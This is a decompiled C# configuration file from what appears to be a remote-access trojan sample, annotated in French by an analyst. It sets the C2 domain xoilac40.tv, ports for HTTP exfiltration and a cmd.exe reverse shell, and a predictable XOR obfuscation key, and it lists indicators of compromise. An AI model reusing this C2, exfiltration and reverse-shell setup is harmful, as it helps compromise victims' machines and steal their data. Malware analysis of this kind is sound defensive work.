// =============================================================================
// Config.cs — Paramètres réseau et clé d'obfuscation du canal C2
// =============================================================================
// Rôle : centraliser l'hôte de commande-et-contrôle (C2), les ports attendus,
// et la clé XOR utilisée avant l'envoi HTTP des journaux (SendToC2 dans Program.cs).
//
// Ce fichier ne contient pas de logique active : uniquement des constantes et un
// constructeur statique qui fixe C2_DOMAIN et dérive XOR_KEY.
//
// Consommateurs (Program.cs) :
//   • SendToC2          → GET http://{C2_DOMAIN}:{C2_PORT}/log?d={payload}
//   • StartCommandExecutor → GET http://{C2_DOMAIN}:{C2_PORT}/cmd
//   • StartReverseShell → TcpClient({C2_DOMAIN}, REVERSE_SHELL_PORT) + cmd.exe
//
// IOC / analyse :
//   • Domaine associé à l'échantillon : xoilac40.tv (présent dans le nom du dossier source).
//   • Ports : 22401 (HTTP applicatif), 5555 (shell TCP classique type « bot »).
//
// Particularités de cette build décompilée :
//   1. C2_DOMAIN est initialisé à la chaîne "http://xoilac40.tv" alors que Program.cs
//      préfixe déjà les URL avec "http://" → URLs du type http://http://xoilac40.tv:22401/...
//      et hostname TCP invalide pour TcpClient si le préfixe est conservé tel quel.
//   2. C2_PORT et REVERSE_SHELL_PORT sont déclarés ici mais Program.cs utilise les
//      littéraux 22401 et 5555 en dur — ces constantes sont mortes dans l'état actuel.
//   3. La « clé » XOR est déterministe (i ^ 0xAA) : réversible sans secret, pas du chiffrement.
// =============================================================================

namespace NanoCoreFinal;

/// <summary>
/// Configuration statique du client malveillant : point de contact C2 et clé XOR
/// pour l'exfiltration HTTP. Modifiable au build via recompilation de ce fichier.
/// </summary>
public static class Config
{
	/// <summary>
	/// Port HTTP pour les endpoints /log (télémétrie XOR+base64) et /cmd (polling de commandes).
	/// Non référencé par Program.cs dans cette version (port codé en dur à la même valeur).
	/// </summary>
	public const int C2_PORT = 22401;

	/// <summary>
	/// Port TCP du reverse shell (relais bidirectionnel vers cmd.exe).
	/// Non référencé par Program.cs dans cette version (5555 en dur dans TcpClient).
	/// </summary>
	public const int REVERSE_SHELL_PORT = 5555;

	/// <summary>
	/// Hôte du serveur C2. Initialisé dans le constructeur statique.
	/// ATTENTION : la valeur actuelle inclut le schéma "http://" ; pour un usage correct
	/// il faudrait uniquement le nom d'hôte (ex. "xoilac40.tv") pour TcpClient et Uri HTTP.
	/// </summary>
	public static string C2_DOMAIN;

	/// <summary>
	/// Clé de 32 octets pour XOR cyclique sur le corps UTF-8 avant base64 et envoi GET /log.
	/// Table générée : XOR_KEY[i] = (byte)(i ^ 0xAA) pour i in [0..31].
	/// Exemple : i=0 → 0xAA, i=1 → 0xAB, i=2 → 0xA8, …
	/// Même clé pour chiffrer côté client et pour un analyste qui rejoue SendToC2.
	/// </summary>
	private static readonly byte[] XOR_KEY;

	/// <summary>
	/// Initialise l'infrastructure C2 au premier accès à la classe Config.
	/// </summary>
	static Config()
	{
		// Point de commande embarqué (domaine de campagne / labo selon contexte d'analyse)
		C2_DOMAIN = "http://xoilac40.tv";

		// Pseudo-chiffrement : motif prévisible, pas de secret matériel ni de RNG
		XOR_KEY = new byte[32];
		for (int i = 0; i < XOR_KEY.Length; i++)
		{
			XOR_KEY[i] = (byte)(i ^ 0xAA);
		}
	}

	/// <summary>
	/// Retourne la référence du tableau XOR_KEY (32 octets).
	/// Utilisé dans Program.SendToC2 : bytes[j] ^= xorKey[j % xorKey.Length].
	/// </summary>
	/// <returns>Clé XOR statique partagée par tous les messages /log.</returns>
	public static byte[] GetXorKey()
	{
		return XOR_KEY;
	}
}